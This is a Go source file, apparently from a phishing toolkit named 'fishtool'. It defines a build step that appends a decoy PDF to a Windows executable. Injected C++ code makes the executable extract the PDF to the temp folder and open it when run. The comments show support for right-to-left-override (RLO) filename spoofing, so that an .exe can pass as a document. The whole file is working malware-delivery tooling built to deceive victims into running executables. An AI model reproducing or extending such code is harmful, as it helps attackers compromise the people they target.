package pdf_bundle

import (
	"encoding/json"
	"fmt"
	"strings"

	"fishtool/internal/service/exebuild"
)

type definition struct{ exebuild.DefSpec }

func (definition) Requires() []exebuild.InjectPoint {
	return []exebuild.InjectPoint{exebuild.InjectGlobals, exebuild.InjectFunctions, exebuild.InjectCleanup}
}

var Def exebuild.StepDefinition = definition{DefSpec: exebuild.DefSpec{
	DefName:   "pdf_bundle",
	DefLabel:  "PDF 捆绑",
	DefDesc:   "将诱饵 PDF 捆绑到 EXE 尾部，运行时自动提取并打开；支持自定义诱饵文档",
	DefSchema: json.RawMessage(`{"type":"object","properties":{"pdf_attachment_id":{"type":"string","title":"PDF 诱饵文件","format":"attachment","description":"选择已上传的 PDF 文件，运行时自动提取并打开"}}}`),
	NewStep: func(params json.RawMessage) (exebuild.Step, error) {
		var cfg struct {
			ID string `json:"pdf_attachment_id"`
		}
		if err := exebuild.UnmarshalStepParams("pdf_bundle", params, &cfg); err != nil {
			return nil, err
		}
		return &step{pdfAttachmentID: cfg.ID}, nil
	},
}}

type step struct {
	exebuild.BaseStep
	pdfAttachmentID string
}

func (*step) Name() string          { return "pdf_bundle" }
func (*step) Stage() exebuild.Stage { return exebuild.StageTransform }
func (*step) Priority() int         { return 200 }

func (s *step) Validate(ctx exebuild.StepContext) error {
	if s.pdfAttachmentID != "" && ctx.Attachments == nil {
		return fmt.Errorf("attachment resolver not configured")
	}
	return nil
}

func (s *step) Requires() []exebuild.InjectPoint {
	if s.pdfAttachmentID == "" {
		return nil
	}
	return []exebuild.InjectPoint{exebuild.InjectGlobals, exebuild.InjectFunctions, exebuild.InjectCleanup}
}

func (s *step) Inject(exebuild.StepContext) (exebuild.Injection, error) {
	if s.pdfAttachmentID == "" {
		return exebuild.Injection{}, nil
	}
	marker := stableMarker(s.pdfAttachmentID)
	globals := fmt.Sprintf(`#include <shellapi.h>
	static const char PDF_MARKER[] = "%s";`, marker)

	functions := `
void check_and_open_pdf(const wchar_t* exe_path) {
#ifdef _WIN32
	// Wide pipeline: with an RLO-spoofed filename the path contains U+202E,
	// which has no ANSI/GBK mapping — the self-read must go through the
	// wide command line, never an ANSI argv or ifstream path.
	std::ifstream self(exe_path, std::ios::binary | std::ios::ate);
	if (!self.is_open()) return;

	std::streamsize size = self.tellg();
	self.seekg(0, std::ios::beg);

	std::vector<char> buffer(size);
	if (!self.read(buffer.data(), size)) { self.close(); return; }
	self.close();

	std::string marker_str = PDF_MARKER;
	auto it = std::find_end(buffer.begin(), buffer.end(), marker_str.begin(), marker_str.end());

	if (it != buffer.end()) {
		size_t start = std::distance(buffer.begin(), it) + marker_str.length();
		if (start < buffer.size()) {
			wchar_t temp_path[MAX_PATH];
			GetTempPathW(MAX_PATH, temp_path);
			std::wstring pdf_path = std::wstring(temp_path) + L"document.pdf";

			std::ofstream pdf_file(pdf_path.c_str(), std::ios::binary);
			pdf_file.write(buffer.data() + start, buffer.size() - start);
			pdf_file.close();

			ShellExecuteW(NULL, L"open", pdf_path.c_str(), NULL, NULL, SW_SHOW);
		}
	}
#endif
}

// argv[0] as UTF-16: the ANSI argv mangles U+202E (RLO) to '?', so the
// self-read must come from the wide command line instead.
const wchar_t* self_path_w() {
	int argc = 0;
	LPWSTR* argv = CommandLineToArgvW(GetCommandLineW(), &argc);
	if (argv && argc > 0) {
		static std::wstring path(argv[0]);
		LocalFree(argv);
		return path.c_str();
	}
	if (argv) LocalFree(argv);
	return L"";
}
`

	cleanup := `
	if (sizeof(PDF_MARKER) > 1) { Sleep(1000); check_and_open_pdf(self_path_w()); }`

	return exebuild.Injection{
		Code: map[exebuild.InjectPoint]string{
			exebuild.InjectGlobals:   globals,
			exebuild.InjectFunctions: functions,
			exebuild.InjectCleanup:   cleanup,
		},
	}, nil
}

func (s *step) Transform(ctx exebuild.StepContext, input exebuild.Artifact) (exebuild.Artifact, error) {
	if s.pdfAttachmentID == "" {
		return input, nil
	}
	if ctx.Attachments == nil {
		return input, fmt.Errorf("attachment resolver not configured")
	}
	pdfData, _, err := ctx.Attachments(s.pdfAttachmentID)
	if err != nil {
		return input, err
	}
	if len(pdfData) == 0 {
		return input, nil
	}
	marker := stableMarker(s.pdfAttachmentID)
	bundled := make([]byte, 0, len(input.Data)+len(marker)+len(pdfData))
	bundled = append(bundled, input.Data...)
	bundled = append(bundled, marker...)
	bundled = append(bundled, pdfData...)
	out := input
	out.Data = bundled
	return out, nil
}

func stableMarker(id string) string {
	var clean strings.Builder
	for i := 0; i < len(id) && clean.Len() < 12; i++ {
		c := id[i]
		if (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') || c == '-' || c == '_' {
			clean.WriteByte(c)
		}
	}
	if clean.Len() == 0 {
		return "<<FISHTOOL_PDF_empty>>"
	}
	return "<<FISHTOOL_PDF_" + clean.String() + ">>"
}

func RegisterInto(svc *exebuild.Service) { svc.RegisterDefinition(Def) }
